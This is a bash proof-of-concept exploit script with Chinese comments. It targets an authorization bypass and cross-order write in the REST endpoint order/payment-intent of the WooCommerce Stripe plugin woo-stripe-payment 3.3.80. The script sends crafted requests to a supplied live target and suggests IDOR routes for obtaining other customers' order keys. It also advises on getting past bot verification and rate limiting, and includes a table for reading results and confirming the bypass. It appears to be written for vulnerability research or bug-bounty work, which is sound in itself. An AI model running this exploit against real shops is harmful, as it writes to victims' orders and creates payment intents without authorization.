#!/usr/bin/env bash
# =============================================================================
# Payment Plugins for Stripe WooCommerce (woo-stripe-payment) 3.3.80
#   POST /wp-json/wc-stripe/v1/order/payment-intent
#   鉴权绕过 + 跨订单写入（auth-validate control / IDOR-write，severity medium）
#
# 根因（wordpress.org 官方 woo-stripe-payment 3.3.80 包，行号与线上报错对齐）：
#   includes/controllers/class-wc-stripe-controller-payment-intent.php
#   · register_routes(): 'order/payment-intent'（:56-66）
#       'permission_callback' => '__return_true'
#       args 只有 order_id / order_key / payment_method / payment_method_id
#       ⇒ 零 Cookie / 零 nonce / 零登录即可打
#   · create_payment_intent_from_order():（:198-216）唯一校验是
#       if ( ! $order || ! hash_equals( $order->get_order_key(), $request['order_key'] ) )
#           throw ... 'You are not authorized to update this order.'
#       ⇒ 只验 key、不验归属（没有 current_user / customer_id / order 归属比对）
#   · 校验通过后（:210-211）：
#       $result = $this->create_payment_intent( $request, $payment_intent, $order );
#       $order->update_meta_data( WC_Stripe_Constants::PAYMENT_INTENT, ... );
#       $order->save();                       // 对【他人订单】真实写库
#   · get_create_payment_intent_params():（:264-294）
#       amount   = wc_stripe_add_number_precision( $order->get_total(), $order->get_currency() )
#       currency = $order->get_currency()
#       customer = 该单买家的 Stripe customer id（若存在）
#       ⇒ 以受害者订单的金额/币种/买家 Stripe 客户为参数创建 PaymentIntent
#
# 核心判据：同一 order_id、其余参数完全相同，只换 order_key
#   错误 key → 「You are not authorized to update this order.」   （本站鉴权拒绝）
#   正确 key → 越过鉴权，抵达 Stripe API 层：
#              livemode 站对测试 payment_method_id 的拒绝
#              「You cannot use the test ID 'pm_card_visa' in livemode...」
#              或直接返回 payment_intent.client_secret（完全打通）
#   两条文案不同 ⇒ 绕过成立；完全一致 ⇒ 不成立，本条作废
#
# 前置：需要一个真实订单的 order_key。常见取得路径
#   · WooCommerce /my-account/view-order/{id}/ 缺少归属校验的 IDOR（页面正文回显 pay 链接带 key）
#   · /checkout/order-received/{id}/?key=... 确认页、订单邮件、订单详情页内嵌的 pay 链接
#   · /order-review/pay/{id}/?pay_for_order=true&key=...（WooCommerce 原生 order-pay 路径）
#
# 用法:
#   bash woo_stripe_pi_orderkey_authz_bypass.sh https://<target> <order_id> <order_key> [payment_method_id]
#
# 注意:
#   · 必须直连源站 IPv4：curl -4 -sk --noproxy '*'（经代理常 TLS 断连 / 被边缘层改写 → 假阴性）
#   · 生产站多为 livemode：用 pm_card_visa 这类测试 payment_method 只会被 Stripe 拒绝，
#     这已足以证明「越过本站鉴权」；不要为了看成功回执而换真实 payment_method ——
#     会在他人订单上建可扣款 intent，属真实副作用
#   · 成功路径会对他人的 WooCommerce 订单 update_meta_data + save() 落库 ⇒ 一发即止
#   · order_key 是等价凭据，输出/日志一律脱敏
#   · 【实测坑 1】wc-stripe/v1 可能不出现在 /wp-json/ 的 namespaces 列表里（被其它插件/主题过滤），
#     但路由仍然存活 —— 不要因 index 里没有就判"插件未装"，用 OPTIONS 或直接 POST 判活
#   · 【实测坑 2】连打十几发后会命中站点 Bot Verification（LiteSpeed lsrecaptcha，HTTP 403 返回
#     <title>Bot Verification</title> + grecaptcha）—— 这不是"已修"，是限速：停 3~5 分钟再发，
#     或一次只发 2 发（错误 key + 正确 key）就收手。看到它就别继续怼，否则会打成假阴性
# =============================================================================
set -u
T="${1:?usage: $0 https://<target> <order_id> <order_key> [payment_method_id]}"
OID="${2:?order_id}"; OKEY="${3:?order_key}"; PMID="${4:-pm_card_visa}"
T="${T%/}"
EP="$T/wp-json/wc-stripe/v1/order/payment-intent"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

pi(){ # $1 = order_key ; $2 = 标签
  printf '\n-- %s\n' "$2"
  local out
  out=$(curl -sk -4 --noproxy '*' -m 30 -A "$UA" -H 'Content-Type: application/json' \
       -X POST "$EP" -w $'\n[%{http_code}]' \
       --data-binary "{\"order_id\":${OID},\"order_key\":\"$1\",\"payment_method\":\"stripe_cc\",\"payment_method_id\":\"${PMID}\"}")
  if printf '%s' "$out" | grep -q 'Bot Verification\|lsrecaptcha'; then
     printf '!! 命中站点 Bot Verification（LiteSpeed/lsrecaptcha）—— 限速而非"已修"。停 3~5 分钟或降频后重试这一发。\n'
     return 0
  fi
  printf '%s\n' "$out"
}

echo "== 0) REST 根可达性（/wp-json/ 200 即可；namespace 列不到不算失败）"
curl -sk -4 --noproxy '*' -m 30 -o /tmp/wcstripe_root.json -w '[root %{http_code}] %{size_download}B\n' "$T/wp-json/"

echo; echo "== 0b) 路由判活：OPTIONS 拿参数表"
curl -sk -4 --noproxy '*' -m 30 -A "$UA" -X OPTIONS -o /tmp/wcstripe_opt.json \
     -w '[OPTIONS %{http_code}] %{size_download}B\n' "$EP"
head -c 400 /tmp/wcstripe_opt.json 2>/dev/null; echo

echo; echo "== 1) 阴性基线：伪造 order_key（预期被本站鉴权拒绝，零副作用）"
pi 'wc_order_AAAAAAAAAAAAA' 'WRONG KEY'

echo; echo "== 2) 真 order_key（正样本）"
pi "$OKEY" 'REAL KEY'

echo; echo "== 3) 边界复核：同一 key 匿名打支付页"
curl -sk -4 --noproxy '*' -m 40 -A "$UA" -o /tmp/wcstripe_pay_ok.html \
     -w '[pay(real key) %{http_code}] %{size_download}B\n' \
     "$T/order-review/pay/${OID}/?pay_for_order=true&key=${OKEY}"
curl -sk -4 --noproxy '*' -m 40 -A "$UA" -o /tmp/wcstripe_pay_bad.html \
     -w '[pay(wrong key) %{http_code}] %{size_download}B\n' \
     "$T/order-review/pay/${OID}/?pay_for_order=true&key=wc_order_AAAAAAAAAAAAA"

cat <<'EOF'

== 判读表 ==
「You are not authorized to update this order.」            → 本站鉴权拒绝（错误 key 的阴性基线）
文案切换为 Stripe 侧错误（livemode 拒绝 test pm / 'No such payment_method' 等）
  或 200 {"payment_intent":{...,"client_secret":"pi_..._secret_..."}}  → 已越过鉴权（正样本）
两条文案完全一致                                            → 无绕过，本条作废
403 + <title>Bot Verification</title> / lsrecaptcha          → 站点限速，不是已修；停 3~5 分钟
404 rest_no_route                                          → 插件未装 / 命名空间被裁 / 版本无此路由
401/403 rest_forbidden                                     → permission_callback 已收紧（已修）或 WAF 拦截
500 / "There has been a critical error"                    → 换 sync-payment-intent 的 200/500 oracle 判版本（kb 879）

== 失败常见原因 ==
· order_key 取错订单 / 已被轮换 → 回落成 "not authorized"
· 走了 HTTP 代理 → curl code=000 / TLS unexpected eof，改 --noproxy '*' -4
· /wp-json/ 前缀被改写 → 换 /index.php?rest_route=/wc-stripe/v1/order/payment-intent
· namespaces 里查不到 wc-stripe → 不代表插件没装（实测遇到），用 OPTIONS 判活
· livemode 站 + 测试 payment_method_id → 这是预期的"已越过鉴权"信号，不是失败
· 403 Bot Verification，随后全部 code=000 "Connection reset by peer" → 同一限速加重态；停 5~10 分钟再单发

== 版本对齐（可选，坐实根因）==
curl -sL -o /tmp/wcspi.zip https://downloads.wordpress.org/plugin/woo-stripe-payment.3.3.80.zip
unzip -q -o /tmp/wcspi.zip -d /tmp/wcspi
F=/tmp/wcspi/woo-stripe-payment/includes/controllers/class-wc-stripe-controller-payment-intent.php
sed -n '56,66p'  "$F"   # register_rest_route('order/payment-intent') + permission_callback => '__return_true'
sed -n '198,216p' "$F"  # 唯一校验 hash_equals($order->get_order_key(),...) → create_payment_intent → update_meta_data(PAYMENT_INTENT)+save()
sed -n '264,294p' "$F"  # amount=$order->get_total(), currency=$order->get_currency(), customer=买家 Stripe customer

== 影响边界（别夸大）==
· 已证：匿名者凭他人 order_key 越过鉴权，请求抵达 Stripe API 层，参数取自受害者订单 total/currency/买家 Stripe customer
· 已证：成功路径会对他人订单写 PAYMENT_INTENT meta 并 save()（本次因 Stripe 拒绝未走到该步）
· 已证：正确 key 的匿名支付页 JS 里回吐该单 order_id/currency/total/lineItems（商品名与金额）；错误 key 无 order 对象
· 未证：零元/低价下单、订单状态翻转、发卡 —— 需真实卡或已授权的 livemode payment_method
· 未证：读他人账单 PII（姓名/地址）—— 支付页仍有邮箱二次验证
EOF